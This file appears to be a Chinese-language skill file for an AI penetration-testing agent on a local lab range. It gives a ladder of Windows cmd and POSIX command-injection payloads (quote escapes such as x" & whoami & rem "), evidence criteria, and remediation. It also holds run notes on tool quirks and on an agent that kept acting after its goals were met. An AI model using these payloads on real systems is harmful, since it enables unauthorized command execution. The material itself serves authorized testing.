---
name: cmd-shell-injection-payload-proof
description: Windows cmd / POSIX shell 命令注入的载荷阶梯与定罪方法。适用于参数被双引号拼进 type、ffmpeg、convert、render 等命令（shell=True / os.system / cmd /c）的接口，需要用 `" & whoami & rem "` 一类逃逸串突破引号、并以随机标记 + whoami/hostname 回显证明任意命令执行；含分隔符选择、结尾 rem 吞引号技巧、Windows cmd 不认 `$()`（改用 `%VAR%`/`ver`）、编码与 PowerShell 后端坑，以及「拿到文件内容 / 模板求值不算 RCE」的判据边界。也含靶场类目标的高效开工顺序（先读资产库历史端点台账，别按首页占位名猜路径）。
---

# shell 注入载荷阶梯：从引号逃逸到任意命令回显

## 一句话
用户输入被拼进 `type "%s"` 这类命令时，先闭合引号，再用 `&` / `|` 追加命令。
判据只有一个：**服务端回显了你新加命令的输出**。

## 1. 确认汇点
参数被以下任一方式执行即可注入：
- `subprocess.run(cmd, shell=True)`
- `os.system(cmd)` / `os.popen(cmd)`
- `cmd /c "..."` / `sh -c "..."`
- `'type "%s"' % user_input`（格式化字符串拼命令）

参数名常见：`filename`、`path`、`file`、`template`、`name`、`input`。
源码只用于定位与写 root cause；**源码里的 flag 字面量不能当漏洞证据**。

## 2. 取基线响应
先发一个合法值：
```python
post("/api/render/run", {"filename": "readme.txt"})
# → {"exit":0,"stdout":"...","stderr":"","flag":...}
```
- 响应里有 `exit/stdout/stderr`：命令输出被回显，不需要 OAST。
- Windows 下 `stderr` 常是 GBK 乱码的「系统找不到指定的文件」——说明底层是 cmd.exe 的 `type`。
- 只有 `{"error":...}`：先确认参数名/档位/鉴权，别直接判定无注入。

## 3. Windows cmd 载荷阶梯（一个脚本全跑，别一轮试一个）

| 意图 | payload |
|---|---|
| 闭合双引号 + 串行 | `x" & whoami & rem "` |
| 管道 | `x" \| whoami` |
| 条件串行 | `x" && whoami`、`x" \|\| whoami` |
| 无空格变体 | `x"&whoami&rem"` |
| 读文件对照 | `x" & type C:\Windows\win.ini` |
| 单引号包裹时 | `x' & whoami & rem '` |
| 无引号包裹时 | `x & whoami` 或 `x ; whoami` |

要点：
- **结尾 `& rem "` 用来吞掉原命令剩下的引号**，否则会报 `The syntax of the command is incorrect`。
- 先执行不依赖读文件的命令（`whoami`、`hostname`、`cd`），证明「执行了任意命令」而不是「多读了一个文件」。
- **`&&` / `||` 是条件连接符**：原命令 `type "x"` 因文件不存在返回 exit 1 时，`&&` 后面的命令不会执行（实测空 stdout），`||` 才执行。**首轮一律用 `&`**，别因为 `&&` 没输出就误判「注不进去」。
- 实测两种写法都成立：`x" & echo MARK & whoami & hostname & rem "` 与无空格版 `x"&echo MARK&whoami&rem"`；后者末尾 `rem` 后没有空格会报 `'rem""' 不是内部或外部命令`，但前段命令已执行、标记与身份都已回显——不影响定罪。
- 过滤 `;` 的实现常漏 `&` / `|`；过滤空格的实现用 `"&whoami&rem"`。

## 4. POSIX shell
`x; id`、`x | id`、`x $(id)`、`` x`id` ``、`x && id`、`x%0aid`。
传参时注意 `&`、`%`、`+`、空格的编码差异。

## 5. 定罪证据（三样同现才算铁证）
```python
payload = 'x" & echo PWN_<8位随机> & whoami & hostname & rem "'
# stdout: PWN_9f3a1c2d
#         Administrator
#         PC-20261022XXXX
```
1. **随机标记**：排除「响应里本来就有这个词」。
2. **whoami**：当前进程身份，通常是服务账号，是提权论据。
3. **hostname / cd**：证明真的落到目标主机 shell。

报告给：注入请求原文 + `stdout` 原文 + 处理函数里的拼接行。
修复口径：`subprocess.run(["type", filename], shell=False)`，或 `shlex.quote` + 路径/扩展名白名单。根因是「格式化字符串拼命令 + shell=True」。

随附探针（一条命令跑完整阶梯，实测可复现）：
```
python scripts/cmdi_probe.py --base http://127.0.0.1:8890 \
    --path /api/render/run --param filename --benign secret\flag.txt
```
本轮实测命中：`stdout="PWN_LT4I3Z65 \r\nAdministrator\nPC-20261022WFAS\n"`，`exit=0`。

## 6. 边界：什么不算 RCE 证据
- 参数只被 `open()` / 字典查找使用 → 是路径穿越或 IDOR，不是命令注入。
- 读到文件内容（包括 `flag.txt` 里的 `FLAG{DECOY_...}`）只证明**读文件**；很多靶场对「filename 指向 secret」就无条件在 body 返回 `flag`，合法参数也能拿到。
- 模板表达式求值（`{{config}}` → `name 'config' is not defined`）→ SSTI，另一类漏洞。
- 源码里读到 flag 字面量 = 读考卷。

唯一能区分「命令注入」与「文件读取」的，是回显的**任意命令输出**。

## 7. 踩过的坑（均实测）
1. **Bash 工具是 PowerShell 后端**：`curl` 是 `Invoke-WebRequest` 别名，会报「缺少参数 SessionVariable」；`export`、`for ... do`、heredoc、`| head` 全炸。
   稳定写法：`C:\Windows\System32\curl.exe`（带 `.exe`、不加管道），或 **Write 落盘绝对路径 `.py` → `python C:\abs\x.py`**。
2. **JSON body 一律 Python `json.dumps`**：`curl -d '{"filename":"..."}'` 在 PowerShell 会被拆引号，payload 没发出去却以为「没注入」。
3. **响应用 Python 解析**：控制台中文常 GBK 乱码，容易把成功看成乱码。
4. **标记与命令用 ASCII**：`whoami`、`hostname`、`echo PWN_xxx`。
5. **stdout 为空**：命令可能无输出（`start`、重定向），换 `echo` / `whoami` 复核。
6. 端点 404 可能是档位门而不是「不存在」，报告要带当前 `level`。

## 8. 收口
一条 finding（`OS Command Injection (CWE-78)`，critical）同时 prove「定位汇点」与「可注入任意命令」两条 goal；全 met 立即停手，不再 add_intent、不再派 worker。
单目标任务 planner 一个脚本 3~4 轮即可完成。

## 9. 实测补充（2026-10-29 #742，ARTEX range 8890 L5）
命中原文（可直接当报告模板）：
```
POST /api/render/run  {"filename": "secret\\flag.txt\" & whoami & ver & \""}
→ {"exit":0, "stdout":"Administrator\r\n\r\n<ver 版本行>", "stderr":"", "flag":"FLAG{L5_command_injection_render_run_e58b_<盐>}"}
```
- **Windows cmd 不认 `$()`**：`x" & $(whoami) & rem "` 只会报 `'$(whoami)' 不是内部或外部命令`（cmd 先把 `$` 当普通字符/变量名）。替代：`%USERNAME%`、`%COMPUTERNAME%`、`ver`、`whoami`。POSIX 的 `$()` 只在 `sh -c` 汇点有效。
- **基线必须是 FILES_ROOT（=子进程 cwd）下的相对路径**：`media\logo.txt` 若不在 cwd 下会 exit 1 + 「系统找不到指定的路径」，别据此判「注不进去」。先用 `secret\flag.txt` 或 `media/logo.txt` 拿到 exit 0 再加注入串。
- `body.flag` 与 stdout 是两条独立信号：flag 说明服务端认了这次利用，但**定罪仍只用 stdout 里的标记+whoami**（见 §6），两者都贴最稳。
- 端点存在有档位门：`/api/render/run` 在 `level>=4` 才有，`level<4` 回 404 —— 先 `GET /health` 记档位，报告带 level 列。
- 本轮浪费（老坑复发 3 次）：`curl` 被解析成 `Invoke-WebRequest` 别名、`python3 - <<'EOF'` heredoc、`$(...)` 载荷，各烧一轮。**第一轮就直接 `Write` 落盘 `.py` + `python C:\abs\x.py`**，一次跑完基线+阶梯+对照。
- 收口节奏：2 条 goal（定位汇点 / 证明任意命令执行）+ 1 条 finding 即可，prove 全 met 立即停手。

## 10. 实测补充（2026-10-29 #792，ARTEX range 8890 L5，11 轮收口）
最短路径（**开工前两步代替侦察**）：
```
1) curl.exe -s -i -m 10 http://127.0.0.1:8890/          # 首页 hints 是占位名（/media/<资源名>、/api/<数据导入>），
                                                         # 不要照着占位名逐字猜（本轮烧掉 3 轮猜 /api/import、/media/test）
2) list_assets dsl="8890"                                # 资产库已有历史任务的端点台账：/api/render/run (asset 5184)
                                                         # 直接 `{"filename":"logo.txt"}` 打基线 → 200 + exit/stdout/stderr
3) Write 落盘 .py（json.dumps + urllib + ProxyHandler({})）→ python C:\abs\x.py，一次跑完基线+阶梯+对照
4) report_finding（critical/CWE-78，不传 asset_ids、不传 intent_id）→ prove 2 条 goal
```
- **新坑：不要用 `python -c`，也不要 `cd $env:TEMP` 跑 python**。本轮 `cd $env:TEMP; python -c "import requests"` 直接 Traceback，
  因为 Temp 里有历史遗留的 `re.py` 把标准库 `re` 顶掉了（同名遮蔽）。python 一律在 `C:\Users\Administrator` 或脚本自身目录执行。
- **新坑：`whoami /all` 会失败**。实测 stderr：`whoami: extra operand '/all'` + `Try 'whoami --help'`（GNU coreutils 口径），
  说明 PATH 里的 whoami 不一定是 Windows 原生版；`type "x"` 前缀又是 cmd 语法 → 混合环境。**只用不带参数的 `whoami` / `hostname` / `ver`**。
- **新坑：stdout 编码**。响应用 Python 打印非 ASCII（如 `ϵͳ`）会 `'gbk' codec can't encode character '\u03f5'` 把整个脚本打断。
  固定做法：`sys.stdout=io.TextIOWrapper(sys.stdout.buffer,encoding="utf-8",errors="replace")`，并且**打印 `repr(响应文本)` 而不是原文**，
  否则「成功注入」和「乱码」在控制台上无法区分。
- 本轮可用的最小载荷：`filename = 'x" & whoami & "'` → `exit:1` 但 `stdout="Administrator"`；
  管道式 `x" | whoami` 也通（`exit:0`）。**exit 非 0 不影响定罪**，只要新加命令的输出回显了。
- `report_finding` 传 `intent_id` 且该 id 不是本任务意图 → 报 `intent_id 必须是本任务的意图（关联任务意图只读）`；
  前端为空（未 add_intent）时**直接不传 intent_id** 即可落账（本轮 8476 一次成功）。
- 收口老坑复发：prove 两条 goal 后系统回「本任务所有目标均已达成」→ 同一秒又 `add_intent 8478`（后利用枚举），
  work#28 起跑 **36 秒**被掐断。**全 met = 立刻停，不再 add_intent。**

## 何时失效
- 服务端改 `shell=False` + 参数列表、`shlex.quote`、`secure_filename` + 白名单 → 拼接面断。
- 参数只用于查表 / 读文件 → 转路径穿越或 IDOR 判据。
- 端点要求鉴权 → 先拿低权凭据（登录或 JWT 不验签），注入面本身不变。
